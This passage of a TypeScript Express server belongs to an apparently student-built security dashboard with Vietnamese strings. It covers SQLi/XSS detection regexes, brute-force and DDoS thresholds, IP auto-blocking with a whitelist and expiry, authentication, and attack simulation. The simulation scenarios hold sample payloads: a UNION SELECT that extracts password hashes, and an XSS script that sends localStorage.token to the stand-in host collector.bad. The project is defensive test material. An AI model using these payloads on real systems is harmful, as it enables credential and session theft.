      weeks: 'Tuần 5 – 6',
      title: 'Kết nối Redis Pub/Sub với FastAPI WebSocket đẩy cảnh báo lên Dashboard',
      deliverable: 'Cảnh báo hiển thị tức thì không cần F5 khi phát sinh tấn công.',
      stackTags: ['WebSocket', 'Redis Pub/Sub'],
      completed: true,
    },
    {
      id: 'RM-3-2',
      phaseId: 'phase-3',
      phaseTitle: 'Giai đoạn 3: Cảnh báo Thời gian thực & Tự động Chặn',
      weeks: 'Tuần 5 – 6',
      title: 'Xây dựng Firewall/WAF Enforcer kèm Whitelist & TTL tự gỡ chặn',
      deliverable: 'Ghi rule deny Nginx / iptables, kiểm tra Whitelist trước khi chặn và tự mở khóa sau TTL.',
      stackTags: ['Nginx WAF', 'iptables', 'Redis TTL'],
      completed: true,
    },
    {
      id: 'RM-4-1',
      phaseId: 'phase-4',
      phaseTitle: 'Giai đoạn 4: Hoàn thiện Dashboard, Kiểm thử & Bảo vệ Đồ án',
      weeks: 'Tuần 7 – 8',
      title: 'Xây dựng kịch bản tấn công thử nghiệm (SQLMap/Locust/Hydra hoặc script Python)',
      deliverable: 'Quay video demo đủ 5 tình huống: SQLi, XSS, Brute-force, DDoS và FIM tamper.',
      stackTags: ['httpx', 'Pytest', 'Locust'],
      completed: false,
    },
    {
      id: 'RM-4-2',
      phaseId: 'phase-4',
      phaseTitle: 'Giai đoạn 4: Hoàn thiện Dashboard, Kiểm thử & Bảo vệ Đồ án',
      weeks: 'Tuần 7 – 8',
      title: 'Viết báo cáo đồ án, đo hiệu năng thông lượng & chuẩn bị slide bảo vệ',
      deliverable: 'Tổng hợp biểu đồ độ trễ phát hiện, tỷ lệ chặn thành công và hướng dẫn cài đặt.',
      stackTags: ['Báo cáo', 'Benchmark'],
      completed: false,
    },
  ];

  return {
    events,
    blockedIps,
    whitelist,
    fimFiles,
    vulns,
    rules,
    trafficSeries,
    roadmap,
  };
}

function generateUniqueId(prefix: string, existingIds: Set<string>): string {
  let candidate = '';
  do {
    candidate = `${prefix}-${crypto.randomBytes(3).toString('hex').toUpperCase()}`;
  } while (existingIds.has(candidate));
  existingIds.add(candidate);
  return candidate;
}

function loadState(): PersistedState {
  try {
    if (fs.existsSync(STATE_FILE)) {
      const raw = fs.readFileSync(STATE_FILE, 'utf-8');
      const parsed = JSON.parse(raw) as PersistedState & { phase3Synced?: boolean };
      if (parsed && Array.isArray(parsed.events) && Array.isArray(parsed.rules)) {
        let dirty = false;
        const seenEventIds = new Set<string>();
        parsed.events = parsed.events.map((ev) => {
          const cleanEndpoint = redactSensitiveText(ev.endpoint || '');
          const cleanPayload = redactSensitiveText(ev.payload || '');
          let updated = ev;
          if (cleanEndpoint !== ev.endpoint || cleanPayload !== ev.payload) {
            dirty = true;
            updated = { ...updated, endpoint: cleanEndpoint, payload: cleanPayload };
          }
          if (seenEventIds.has(updated.id)) {
            dirty = true;
            return { ...updated, id: generateUniqueId('EVT', seenEventIds) };
          }
          seenEventIds.add(updated.id);
          return updated;
        });

        if (Array.isArray(parsed.fimFiles)) {
          parsed.fimFiles = parsed.fimFiles.map((f) => {
            if (f.isSimulated === undefined) {
              dirty = true;
              return { ...f, isSimulated: true };
            }
            return f;
          });
        }

        if (!parsed.phase3Synced && Array.isArray(parsed.roadmap)) {
          parsed.roadmap = parsed.roadmap.map((t) =>
            t.phaseId === 'phase-1' || t.phaseId === 'phase-2' || t.phaseId === 'phase-3'
              ? { ...t, completed: true }
              : t,
          );
          parsed.phase3Synced = true;
          dirty = true;
        }
        if (dirty) {
          try {
            saveState(parsed);
          } catch (err) {
            console.warn('[PERSISTENCE] Initial state migration could not be written:', err);
          }
        }
        return parsed;
      }
    }
  } catch {
    // Fallback to initial state if file is unreadable
  }
  const initial = createInitialState();
  try {
    saveState(initial);
  } catch (err) {
    console.warn('[PERSISTENCE] Initial state seed could not be written:', err);
  }
  return initial;
}

function saveState(stateToSave: PersistedState): void {
  try {
    if (!fs.existsSync(DATA_DIR)) {
      fs.mkdirSync(DATA_DIR, { recursive: true });
    }
    const tmpFile = `${STATE_FILE}.tmp`;
    fs.writeFileSync(tmpFile, JSON.stringify(stateToSave, null, 2), 'utf-8');
    fs.renameSync(tmpFile, STATE_FILE);
  } catch (err) {
    throw new PersistenceError(
      `Không thể lưu trạng thái hệ thống vào ${STATE_FILE}: ${err instanceof Error ? err.message : String(err)}`,
    );
  }
}

const state: PersistedState = loadState();
const sseClients = new Set<Response>();
const slidingWindows = new Map<string, number[]>();

function computeSnapshot(): SentinelSnapshot {
  const criticalAlerts = state.events.filter(
    (e) => (e.severity === 'Critical' || e.severity === 'High') && e.status !== 'Acknowledged',
  ).length;
  const fimAlerts = state.fimFiles.filter((f) => f.status !== 'Verified').length;
  const openVulns = state.vulns.filter((v) => v.status === 'Open').length;

  return {
    dataSourceMode: 'simulation',
    fastapiConfigured: Boolean(FASTAPI_BACKEND_URL),
    events: state.events.map((ev) => ({
      ...ev,
      endpoint: redactSensitiveText(ev.endpoint),
      payload: redactSensitiveText(ev.payload),
    })),
    blockedIps: state.blockedIps,
    whitelist: state.whitelist,
    fimFiles: state.fimFiles.map((f) => ({ ...f, isSimulated: f.isSimulated ?? true })),
    vulns: state.vulns,
    rules: state.rules,
    trafficSeries: state.trafficSeries,
    roadmap: state.roadmap,
    stats: {
      totalEvents24h: state.events.length,
      criticalAlerts,
      activeBlockedIps: state.blockedIps.length,
      fimAlerts,
      openVulns,
    },
  };
}

function broadcast(eventName: string, data: unknown): void {
  const payload = `event: ${eventName}\ndata: ${JSON.stringify(data)}\n\n`;
  for (const client of sseClients) {
    try {
      client.write(payload);
    } catch {
      sseClients.delete(client);
    }
  }
}

function isWhitelisted(ip: string): boolean {
  return state.whitelist.some((w) => w.ip === ip);
}

function applyBlockIp(params: {
  ip: string;
  reason: string;
  triggerType: 'Auto-Rule' | 'Manual';
  attackType: AttackType | 'Policy';
  layer: EnforcementLayer;
  ttlMinutes: number;
}): { blocked: boolean; entry?: BlockedIpEntry; skippedReason?: string } {
  if (isWhitelisted(params.ip)) {
    return {
      blocked: false,
      skippedReason: `IP ${params.ip} nằm trong Whitelist bảo vệ nên không bị chặn.`,
    };
  }

  const existing = state.blockedIps.find((b) => b.ip === params.ip);
  const expiresAt = params.ttlMinutes > 0 ? minutesFromNowIso(params.ttlMinutes) : null;

  if (existing) {
    existing.hitCount += 1;
    existing.reason = params.reason;
    existing.expiresAt = expiresAt;
    existing.blockedAt = new Date().toISOString();
    existing.enforcementStatus = 'simulation_only';
    saveState(state);
    return { blocked: true, entry: existing };
  }

  const entry: BlockedIpEntry = {
    ip: params.ip,
    reason: params.reason,
    triggerType: params.triggerType,
    attackType: params.attackType,
    layer: params.layer,
    enforcementStatus: 'simulation_only',
    blockedAt: new Date().toISOString(),
    expiresAt,
    hitCount: 1,
  };
  state.blockedIps.unshift(entry);
  saveState(state);
  return { blocked: true, entry };
}

function decodeMultiPass(raw: string): string {
  let current = raw;
  for (let i = 0; i < 2; i += 1) {
    try {
      const decoded = decodeURIComponent(current.replace(/\+/g, ' '));
      if (decoded === current) break;
      current = decoded;
    } catch {
      break;
    }
  }
  return current
    .replace(/&lt;/gi, '<')
    .replace(/&gt;/gi, '>')
    .replace(/&quot;/gi, '"')
    .replace(/&#39;/gi, "'");
}

const SQLI_PATTERNS: Array<{ name: string; regex: RegExp }> = [
  { name: 'UNION SELECT', regex: /\bunion\s+(all\s+)?select\b/i },
  { name: 'Boolean Tautology', regex: /('\s*or\s+['"]?\d+['"]?\s*=\s*['"]?\d+|"\s*or\s+1\s*=\s*1)/i },
  { name: 'SQL Comment / Stacked Query', regex: /(;\s*(drop|delete|update|insert)\s+|--(\s|$)|\/\*.*?\*\/)/i },
  { name: 'Time-Based Blind SQLi', regex: /\b(sleep|pg_sleep)\s*\(|\bwaitfor\s+delay\b/i },
];

const XSS_PATTERNS: Array<{ name: string; regex: RegExp }> = [
  { name: '<script> tag', regex: /<\s*script\b[^>]*>/i },
  {
    name: 'Inline Event Handler (onerror/onload)',
    regex: /\bon(error|load|mouseover|focus|click|toggle|input|submit|animationstart)\s*=/i,
  },
  { name: 'javascript: URI', regex: /javascript\s*:/i },
];

function recordWindowHit(key: string, windowSeconds: number): number {
  const now = Date.now();
  const cutoff = now - windowSeconds * 1000;
  const list = (slidingWindows.get(key) || []).filter((ts) => ts >= cutoff);
  list.push(now);
  slidingWindows.set(key, list);
  return list.length;
}

function ingestDetection(input: {
  sourceIp: string;
  origin?: string;
  method: string;
  endpoint: string;
  payload: string;
  forcedType?: AttackType;
  burstCount?: number;
  isSimulated?: boolean;
}): { event: AttackEvent | null; blockNote?: string } {
  const safeEndpoint = redactSensitiveText(input.endpoint);
  const safeInputPayload = redactSensitiveText(input.payload);
  const normalizedPayload = decodeMultiPass(`${input.endpoint} ${input.payload}`);
  const commentCollapsed = normalizedPayload.replace(/\/\*.*?\*\//g, '');
  const commentSpaced = normalizedPayload.replace(/\/\*.*?\*\//g, ' ');

  const sqliRule = state.rules.find((r) => r.id === 'RULE-SQLI-01');
  const xssRule = state.rules.find((r) => r.id === 'RULE-XSS-01');
  const bfRule = state.rules.find((r) => r.id === 'RULE-BF-01');
  const ddosRule = state.rules.find((r) => r.id === 'RULE-DDOS-01');

  let matchedType: AttackType | null = null;
  let matchedRule: DetectionRule | undefined;
  let matchedPattern = '';
  let severity: Severity = 'Medium';

  if (input.forcedType === 'SQLi' || (!input.forcedType && sqliRule?.enabled)) {
    for (const p of SQLI_PATTERNS) {
      const targets =
        p.name === 'SQL Comment / Stacked Query'
          ? [normalizedPayload]
          : [normalizedPayload, commentCollapsed, commentSpaced];
      if (targets.some((t) => p.regex.test(t))) {
        matchedType = 'SQLi';
        matchedRule = sqliRule;
        matchedPattern = p.name;
        severity = sqliRule?.severity || 'Critical';
        break;
      }
    }
  }

  if (!matchedType && (input.forcedType === 'XSS' || (!input.forcedType && xssRule?.enabled))) {
    for (const p of XSS_PATTERNS) {
      if (p.regex.test(normalizedPayload)) {
        matchedType = 'XSS';
        matchedRule = xssRule;
        matchedPattern = p.name;
        severity = xssRule?.severity || 'High';
        break;
      }
    }
  }

  if (
    !matchedType &&
    bfRule?.enabled &&
    (input.forcedType === 'Brute-force' || input.endpoint.toLowerCase().includes('/auth/login'))
  ) {
    const count = recordWindowHit(`bf:${input.sourceIp}`, bfRule.windowSeconds);
    const total = input.forcedType === 'Brute-force' ? Math.max(count, input.burstCount || bfRule.thresholdValue + 3) : count;
    if (total >= bfRule.thresholdValue) {
      matchedType = 'Brute-force';
      matchedRule = bfRule;
      matchedPattern = `failed_logins=${total} > ${bfRule.thresholdValue} / ${bfRule.windowSeconds}s`;
      severity = bfRule.severity;
    }
  }

  if (!matchedType && ddosRule?.enabled) {
    const count = recordWindowHit(`ddos:${input.sourceIp}`, ddosRule.windowSeconds);
    const total = input.forcedType === 'DDoS' ? Math.max(count, input.burstCount || ddosRule.thresholdValue + 35) : count;
    if (total >= ddosRule.thresholdValue) {
      matchedType = 'DDoS';
      matchedRule = ddosRule;
      matchedPattern = `rps=${total} > ${ddosRule.thresholdValue} / ${ddosRule.windowSeconds}s`;
      severity = ddosRule.severity;
    }
  }

  if (!matchedType || !matchedRule || !matchedRule.enabled) {
    return { event: null };
  }

  let autoBlocked = false;
  let blockNote: string | undefined;
  const layer: EnforcementLayer = matchedType === 'DDoS' ? 'Firewall iptables' : 'WAF Nginx';

  if (matchedRule.autoBlock) {
    const res = applyBlockIp({
      ip: input.sourceIp,
      reason: `${matchedRule.name} (${matchedPattern})`,
      triggerType: 'Auto-Rule',
      attackType: matchedType,
      layer,
      ttlMinutes: matchedRule.blockTtlMinutes,
    });
    autoBlocked = res.blocked;
    blockNote = res.skippedReason;
  }

  const existingEventIds = new Set(state.events.map((e) => e.id));
  const newEvent: AttackEvent = {
    id: generateUniqueId('EVT', existingEventIds),
    timestamp: new Date().toISOString(),
    sourceIp: input.sourceIp,
    origin: input.origin || (input.isSimulated ? 'Mô phỏng · Simulator' : 'Authenticated Ingest'),
    method: input.method,
    endpoint: safeEndpoint,
    attackType: matchedType,
    severity,
    ruleId: matchedRule.id,
    ruleName: matchedRule.name,
    payload: safeInputPayload,
    matchedPattern,
    status: autoBlocked ? 'Blocked' : 'Logged',
    autoBlocked,
    isSimulated: Boolean(input.isSimulated),
  };

  state.events.unshift(newEvent);
  if (state.events.length > 80) {
    state.events = state.events.slice(0, 80);
  }

  const spike = matchedType === 'DDoS' ? 95 : matchedType === 'Brute-force' ? 28 : 12;
  state.trafficSeries.push({
    time: formatClock(new Date()),
    normalRps: 0,
    attackRps: spike,
    blockedCount: autoBlocked ? spike : 1,
  });
  if (state.trafficSeries.length > 20) {
    state.trafficSeries = state.trafficSeries.slice(-20);
  }

  saveState(state);
  broadcast('snapshot', computeSnapshot());
  return { event: newEvent, blockNote };
}

function expireBlockedIps(): void {
  const now = Date.now();
  const before = state.blockedIps.length;
  state.blockedIps = state.blockedIps.filter((item) => {
    if (!item.expiresAt) return true;
    return new Date(item.expiresAt).getTime() > now;
  });
  if (state.blockedIps.length !== before) {
    saveState(state);
    broadcast('snapshot', computeSnapshot());
  }
}

setInterval(() => {
  try {
    expireBlockedIps();
  } catch (err) {
    console.error('[PERSISTENCE] Failed to persist TTL expiration:', err);
  }
  const cutoff = Date.now() - 120_000;
  for (const [key, timestamps] of slidingWindows.entries()) {
    const fresh = timestamps.filter((ts) => ts >= cutoff);
    if (fresh.length === 0) {
      slidingWindows.delete(key);
    } else {
      slidingWindows.set(key, fresh);
    }
  }
  pruneRateBuckets();
  pruneRevokedTokens();
}, 6000);

let activeDataMode: 'simulation' | 'fastapi' = FASTAPI_BACKEND_URL ? 'fastapi' : 'simulation';
let cachedFastApiToken = '';
let fastApiWs: WebSocket | null = null;
let wsReconnectTimer: ReturnType<typeof setTimeout> | null = null;
let wsConnecting = false;
let wsReconnectAttempt = 0;

function buildFastApiWsUrl(ticket: string): string {
  const parsed = new URL(FASTAPI_BACKEND_URL);
  const wsProto = parsed.protocol === 'https:' ? 'wss:' : 'ws:';
  return `${wsProto}//${parsed.host}/ws/alerts?ticket=${encodeURIComponent(ticket)}`;
}

function stopFastApiWsBridge(): void {
  if (wsReconnectTimer) {
    clearTimeout(wsReconnectTimer);
    wsReconnectTimer = null;
  }
  wsConnecting = false;
  wsReconnectAttempt = 0;
  if (fastApiWs) {
    const target = fastApiWs;
    fastApiWs = null;
    try {
      target.close();
    } catch {
      // Ignore close error
    }
  }
}

function scheduleFastApiWsReconnect(): void {
  if (wsReconnectTimer || activeDataMode !== 'fastapi' || !FASTAPI_BACKEND_URL || sseClients.size === 0) {
    return;
  }
  const delayMs = Math.min(15_000, 1000 * 2 ** Math.min(wsReconnectAttempt, 4));
  wsReconnectTimer = setTimeout(() => {
    wsReconnectTimer = null;
    void ensureFastApiWsBridge();
  }, delayMs);
}

async function ensureFastApiWsBridge(): Promise<void> {
  if (activeDataMode !== 'fastapi' || !FASTAPI_BACKEND_URL || sseClients.size === 0) {
    return;
  }
  if (
    wsConnecting ||
    (fastApiWs && (fastApiWs.readyState === WebSocket.OPEN || fastApiWs.readyState === WebSocket.CONNECTING))
  ) {
    return;
  }

  wsConnecting = true;
  try {
    const ticketResp = await callFastApi('/api/v1/auth/ws-ticket', { method: 'POST' });
    if (!ticketResp.ok) {
      throw new Error(`ws-ticket HTTP ${ticketResp.status}`);
    }
    const ticketData = (await ticketResp.json()) as { ticket?: string };
    if (!ticketData.ticket) {
      throw new Error('ws-ticket missing ticket');
    }

    const ws = new WebSocket(buildFastApiWsUrl(ticketData.ticket));
    fastApiWs = ws;

    ws.addEventListener('open', () => {
      wsConnecting = false;
      wsReconnectAttempt = 0;
    });

    ws.addEventListener('message', async (ev) => {
      try {
        const parsed = typeof ev.data === 'string' ? JSON.parse(ev.data) : ev.data;
        broadcast('alert', parsed);
      } catch {
        // Ignore unparseable WS frame
      }
      if (sseClients.size > 0 && activeDataMode === 'fastapi') {
        const snap = await resolveCurrentSnapshot();
        broadcast('snapshot', snap);
      }
    });

    const handleDisconnect = () => {
      wsConnecting = false;
      if (fastApiWs === ws) {
        fastApiWs = null;
      }
      wsReconnectAttempt = Math.min(wsReconnectAttempt + 1, 5);
      scheduleFastApiWsReconnect();
    };

    ws.addEventListener('close', handleDisconnect);
    ws.addEventListener('error', handleDisconnect);
  } catch (err) {
    wsConnecting = false;
    wsReconnectAttempt = Math.min(wsReconnectAttempt + 1, 5);
    console.warn('[WS-BRIDGE] FastAPI WebSocket bridge reconnect scheduled:', err instanceof Error ? err.message : err);
    scheduleFastApiWsReconnect();
  }
}

async function callFastApi(
  apiPath: string,
  init: RequestInit = {},
): Promise<globalThis.Response> {
  if (!FASTAPI_BACKEND_URL) {
    throw new Error('FASTAPI_BACKEND_URL chưa được cấu hình.');
  }
  const fastApiPassword = (process.env.FASTAPI_ADMIN_PASSWORD || ENV_ADMIN_PASSWORD).trim();
  const ensureToken = async () => {
    if (cachedFastApiToken) return cachedFastApiToken;
    if (!fastApiPassword) {
      throw new Error('Thiếu FASTAPI_ADMIN_PASSWORD để xác thực với backend FastAPI.');
    }
    const loginRes = await fetch(`${FASTAPI_BACKEND_URL}/api/v1/auth/login`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ password: fastApiPassword }),
    });
    if (!loginRes.ok) {
      throw new Error(`Không thể xác thực với FastAPI (${loginRes.status}).`);
    }
    const loginJson = (await loginRes.json()) as { token?: string };
    cachedFastApiToken = loginJson.token || '';
    return cachedFastApiToken;
  };

  let token = await ensureToken();
  const send = (bearer: string) =>
    fetch(`${FASTAPI_BACKEND_URL}${apiPath}`, {
      ...init,
      headers: {
        ...(init.headers || {}),
        Authorization: `Bearer ${bearer}`,
      },
    });

  let resp = await send(token);
  if (resp.status === 401) {
    cachedFastApiToken = '';
    token = await ensureToken();
    resp = await send(token);
  }
  return resp;
}

async function resolveCurrentSnapshot(): Promise<SentinelSnapshot> {
  if (activeDataMode === 'fastapi' && FASTAPI_BACKEND_URL) {
    try {
      const resp = await callFastApi('/api/v1/snapshot');
      if (resp.ok) {
        const live = (await resp.json()) as SentinelSnapshot;
        return {
          ...live,
          dataSourceMode: 'fastapi',
          fastapiConfigured: true,
          roadmap: state.roadmap,
        };
      }
    } catch {
      // Fallback safely to simulation mode with clear indicator if FastAPI unreachable
    }
  }
  return computeSnapshot();
}

async function startServer() {
  validateExpressStartupSecurity();

  const app = express();
  app.use(express.json({ limit: '256kb' }));

  app.use('/api', (req: Request, res: Response, next: NextFunction) => {
    if (IS_PRODUCTION && req.path !== '/health' && !hasDirectTlsCertificates() && !isRequestHttps(req)) {
      res.status(403).json({
        error: 'Môi trường production yêu cầu kết nối HTTPS cho thông tin xác thực và API quản trị.',
      });
      return;
    }
    const clientIp = resolveTrustedIp(req);
    if (!checkRateLimit(`api:${clientIp}`, 180)) {
      res.status(429).json({ error: 'Vượt quá giới hạn tần suất yêu cầu (Rate limit).' });
      return;
    }
    next();
  });

  app.get('/api/health', (_req: Request, res: Response) => {
    res.json({ status: 'ok', service: 'appsec-sentinel' });
  });

  app.get('/api/auth/status', (_req: Request, res: Response) => {
    const stored = loadClaimedAdminCredential();
    const setupAllowed = !(IS_PRODUCTION && Boolean(FASTAPI_BACKEND_URL));
    const setupRequired = setupAllowed && !ENV_ADMIN_PASSWORD && stored === null;
    res.json({
      setupRequired,
      bootstrapRequired: setupRequired && IS_PRODUCTION,
      isProduction: IS_PRODUCTION,
      fastapiConfigured: Boolean(FASTAPI_BACKEND_URL),
    });
  });

  app.post('/api/auth/setup', (req: Request, res: Response) => {
    const clientIp = resolveTrustedIp(req);
    if (!checkRateLimit(`auth:${clientIp}`, 10)) {
      res.status(429).json({ error: 'Quá nhiều lần thử xác thực. Vui lòng đợi 1 phút.' });
      return;
    }
    const setupBlockedByPolicy = Boolean(ENV_ADMIN_PASSWORD) || (IS_PRODUCTION && Boolean(FASTAPI_BACKEND_URL));
    if (setupBlockedByPolicy) {
      res.status(403).json({ error: 'Mật khẩu quản trị đã được cấu hình qua môi trường máy chủ.' });
      return;
    }
    if (loadClaimedAdminCredential() !== null) {
      res.status(409).json({ error: 'Mật khẩu quản trị ban đầu đã được thiết lập trước đó.' });
      return;
    }
    const { password, bootstrapToken } = req.body as { password?: string; bootstrapToken?: string };
    if (IS_PRODUCTION) {
      const cleanBootstrap = typeof bootstrapToken === 'string' ? bootstrapToken.trim() : '';
      if (!verifyBootstrapToken(cleanBootstrap)) {
        res.status(403).json({
          error:
            'Mã Bootstrap không hợp lệ hoặc bị thiếu. Trong môi trường production cần SOC_BOOTSTRAP_TOKEN hoặc mã khởi tạo một lần từ log máy chủ.',
        });
        return;
      }
    }
    const minLen = IS_PRODUCTION ? 10 : 6;
    const cleanPass = typeof password === 'string' ? password.trim() : '';
    if (cleanPass.length < minLen || cleanPass.length > 128 || INSECURE_PASSWORDS.has(cleanPass.toLowerCase())) {
      res.status(400).json({
        error: `Mật khẩu phải từ ${minLen}–128 ký tự và không dùng mật khẩu yếu mặc định.`,
      });
      return;
    }
    saveClaimedAdminCredential(cleanPass);
    clearBootstrapToken();
    const token = issueBearerToken('soc-admin');
    res.json({ ok: true, token });
  });

  app.post('/api/auth/login', (req: Request, res: Response) => {
    const clientIp = resolveTrustedIp(req);
    if (!checkRateLimit(`auth:${clientIp}`, 10)) {
      res.status(429).json({ error: 'Quá nhiều lần thử đăng nhập. Vui lòng đợi 1 phút.' });
      return;
    }
    const { password } = req.body as { password?: string };
    const cleanPass = typeof password === 'string' ? password.trim() : '';
    const stored = loadClaimedAdminCredential();
    if (!ENV_ADMIN_PASSWORD && !stored) {
      res.status(409).json({ error: 'Chưa thiết lập mật khẩu quản trị lần đầu.' });
      return;
    }
    if (!cleanPass || !verifyPasswordConstantTime(cleanPass, ENV_ADMIN_PASSWORD, stored)) {
      res.status(401).json({ error: 'Mật khẩu quản trị không chính xác.' });
      return;
    }
    const token = issueBearerToken('soc-admin');
    res.json({ ok: true, token });
  });

  const requireAuth = (req: Request, res: Response, next: () => void) => {
    const header = req.headers.authorization;
    if (!header || !header.startsWith('Bearer ')) {
      res.status(401).json({ error: 'Yêu cầu đăng nhập quản trị (Authorization Bearer).' });
      return;
    }
    const token = header.slice(7).trim();
    const verified = verifyBearerToken(token);
    if (!verified) {
      res.status(401).json({ error: 'Phiên đăng nhập không hợp lệ hoặc đã hết hạn.' });
      return;
    }
    (req as Request & { authPayload?: { sub: string; exp: number; jti: string } }).authPayload = verified;
    next();
  };

  app.post('/api/auth/logout', requireAuth, (req: Request, res: Response) => {
    const authPayload = (req as Request & { authPayload?: { exp: number; jti: string } }).authPayload;
    if (authPayload) {
      pruneRevokedTokens();
      revokedTokens.set(authPayload.jti, authPayload.exp);
    }
    res.json({ ok: true });
  });

  app.post('/api/mode', requireAuth, async (req: Request, res: Response) => {
    const { mode } = req.body as { mode?: 'simulation' | 'fastapi' };
    if (mode === 'fastapi' && !FASTAPI_BACKEND_URL) {
      res.status(400).json({ error: 'Chưa cấu hình FASTAPI_BACKEND_URL trên máy chủ.' });
      return;
    }
    if (mode === 'fastapi' || mode === 'simulation') {
      activeDataMode = mode;
      if (mode === 'simulation') {
        stopFastApiWsBridge();
      } else if (sseClients.size > 0) {
        void ensureFastApiWsBridge();
      }
    }
    const snapshot = await resolveCurrentSnapshot();
    broadcast('snapshot', snapshot);
    res.json({ ok: true, mode: activeDataMode, snapshot });
  });

  app.get('/api/snapshot', requireAuth, async (_req: Request, res: Response) => {
    expireBlockedIps();
    res.json(await resolveCurrentSnapshot());
  });

  app.get('/api/stream', requireAuth, async (req: Request, res: Response) => {
    res.setHeader('Content-Type', 'text/event-stream');
    res.setHeader('Cache-Control', 'no-cache');
    res.setHeader('Connection', 'keep-alive');
    res.flushHeaders();

    sseClients.add(res);
    if (activeDataMode === 'fastapi' && FASTAPI_BACKEND_URL) {
      void ensureFastApiWsBridge();
    }
    res.write(`event: snapshot\ndata: ${JSON.stringify(await resolveCurrentSnapshot())}\n\n`);

    const keepAlive = setInterval(() => {
      try {
        res.write(': keepalive\n\n');
      } catch {
        clearInterval(keepAlive);
        sseClients.delete(res);
        if (sseClients.size === 0) {
          stopFastApiWsBridge();
        }
      }
    }, 20_000);

    req.on('close', () => {
      clearInterval(keepAlive);
      sseClients.delete(res);
      if (sseClients.size === 0) {
        stopFastApiWsBridge();
      }
    });
  });

  const asyncHandler =
    (fn: (req: Request, res: Response, next: NextFunction) => Promise<void>) =>
    (req: Request, res: Response, next: NextFunction) => {
      Promise.resolve(fn(req, res, next)).catch(next);
    };

  app.post('/api/ingest', requireAuth, asyncHandler(async (req: Request, res: Response) => {
    const { method, endpoint, payload } = req.body as {
      method?: string;
      endpoint?: string;
      payload?: string;
    };
    if (!endpoint || !payload) {
      res.status(400).json({ error: 'Thiếu trường bắt buộc: endpoint hoặc payload.' });
      return;
    }
    const trustedIp = resolveTrustedIp(req);
    if (activeDataMode === 'fastapi' && FASTAPI_BACKEND_URL) {
      try {
        const resp = await callFastApi('/api/v1/ingest', {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            'X-Forwarded-For': trustedIp,
            'X-Real-IP': trustedIp,
          },
          body: JSON.stringify({
            method: String(method || 'POST').toUpperCase(),
            endpoint: String(endpoint).trim(),
            payload: String(payload),
            origin: 'Dashboard Live Ingest',
          }),
        });
        const json = await resp.json();
        const snapshot = await resolveCurrentSnapshot();
        if (resp.ok) {
          broadcast('snapshot', snapshot);
        }
        res.status(resp.status).json({ ...json, snapshot });
        return;
      } catch {
        res.status(502).json({ error: 'Không kết nối được FastAPI backend.' });
        return;
      }
    }

    const result = ingestDetection({
      sourceIp: trustedIp,
      method: String(method || 'POST').toUpperCase(),
      endpoint: String(endpoint).trim(),
      payload: String(payload),
      isSimulated: false,
    });
    res.json({
      detected: Boolean(result.event),
      event: result.event,
      blockNote: result.blockNote,
      snapshot: computeSnapshot(),
    });
  }));

  app.post('/api/simulate', requireAuth, (req: Request, res: Response) => {
    if (activeDataMode === 'fastapi' && FASTAPI_BACKEND_URL) {
      res.status(400).json({
        error: 'Không thể chạy kịch bản mô phỏng khi đang kết nối FastAPI Live. Hãy chuyển về Chế độ Mô phỏng để thử nghiệm.',
      });
      return;
    }
    const { scenario, sourceIp } = req.body as { scenario?: string; sourceIp?: string };
    const ip = (sourceIp || '').trim();

    if (scenario === 'sqli') {
      const targetIp = ip || `194.26.135.${Math.floor(20 + Math.random() * 200)}`;
      const result = ingestDetection({
        sourceIp: targetIp,
        origin: 'BG · Mô phỏng tấn công',
        method: 'GET',
        endpoint: '/api/v1/orders?id=104',
        payload: "id=104' UNION SELECT id, email, password_hash FROM accounts--",
        forcedType: 'SQLi',
        isSimulated: true,
      });
      res.json({ ok: true, scenario, ...result, snapshot: computeSnapshot() });
      return;
    }

    if (scenario === 'xss') {
      const targetIp = ip || `172.104.48.${Math.floor(15 + Math.random() * 210)}`;
      const result = ingestDetection({
        sourceIp: targetIp,
        origin: 'SG · Mô phỏng tấn công',
        method: 'POST',
        endpoint: '/api/v1/feedback',
        payload: '{"message":"<script>fetch(\'https://collector.bad/steal?t=\'+localStorage.token)</script>"}',
        forcedType: 'XSS',
        isSimulated: true,
      });
      res.json({ ok: true, scenario, ...result, snapshot: computeSnapshot() });
      return;
    }

    if (scenario === 'bruteforce') {
      const targetIp = ip || `185.156.73.${Math.floor(10 + Math.random() * 220)}`;
      const bfRule = state.rules.find((r) => r.id === 'RULE-BF-01');
      const burst = Math.max(16, (bfRule?.thresholdValue ?? 10) + 6);
      const result = ingestDetection({
        sourceIp: targetIp,
        origin: 'RO · Mô phỏng tấn công',
        method: 'POST',
        endpoint: '/api/v1/auth/login',
        payload: `{"username":"root","password":"[REDACTED]","attempts_in_60s":${burst}}`,
        forcedType: 'Brute-force',
        burstCount: burst,
        isSimulated: true,
      });
      res.json({ ok: true, scenario, ...result, snapshot: computeSnapshot() });
      return;
    }

    if (scenario === 'ddos') {
      const targetIp = ip || `95.214.55.${Math.floor(10 + Math.random() * 220)}`;
      const ddosRule = state.rules.find((r) => r.id === 'RULE-DDOS-01');
      const burst = Math.max(214, (ddosRule?.thresholdValue ?? 120) + 40);
      const result = ingestDetection({
        sourceIp: targetIp,
        origin: 'PL · Botnet mô phỏng',
        method: 'GET',
        endpoint: '/api/v1/catalog/search',
        payload: `burst_rate=${burst} req/10s · syn_flood=false · ua=curl/8.5`,
        forcedType: 'DDoS',
        burstCount: burst,
        isSimulated: true,
      });
      res.json({ ok: true, scenario, ...result, snapshot: computeSnapshot() });
      return;
    }

    if (scenario === 'fim_tamper') {
      const fimRule = state.rules.find((r) => r.id === 'RULE-FIM-01');
      const targetFile =
        state.fimFiles.find((f) => f.status === 'Verified') || state.fimFiles[0];
      targetFile.currentSha256 = sha256(`tampered-${Date.now()}-${targetFile.path}`);
      targetFile.status = 'Modified';
      targetFile.lastChecked = new Date().toISOString();
      targetFile.changedBy = 'uid=33 (unauthorized-shell)';

      const existingEventIds = new Set(state.events.map((e) => e.id));
      const fimEvent: AttackEvent = {
        id: generateUniqueId('EVT', existingEventIds),
        timestamp: new Date().toISOString(),
        sourceIp: '10.0.4.15',
        origin: 'Mô phỏng · app-node-01',
        method: 'FS_WRITE',
        endpoint: targetFile.path,
        attackType: 'FIM',
        severity: fimRule?.severity || 'Critical',
        ruleId: fimRule?.id || 'RULE-FIM-01',
        ruleName: fimRule?.name || 'Sai lệch mã băm SHA-256 tệp nhạy cảm',
        payload: `baseline=${targetFile.baselineSha256.slice(0, 16)}... != current=${targetFile.currentSha256.slice(0, 16)}...`,
        matchedPattern: 'SHA256_MISMATCH',
        status: 'Logged',
        autoBlocked: false,
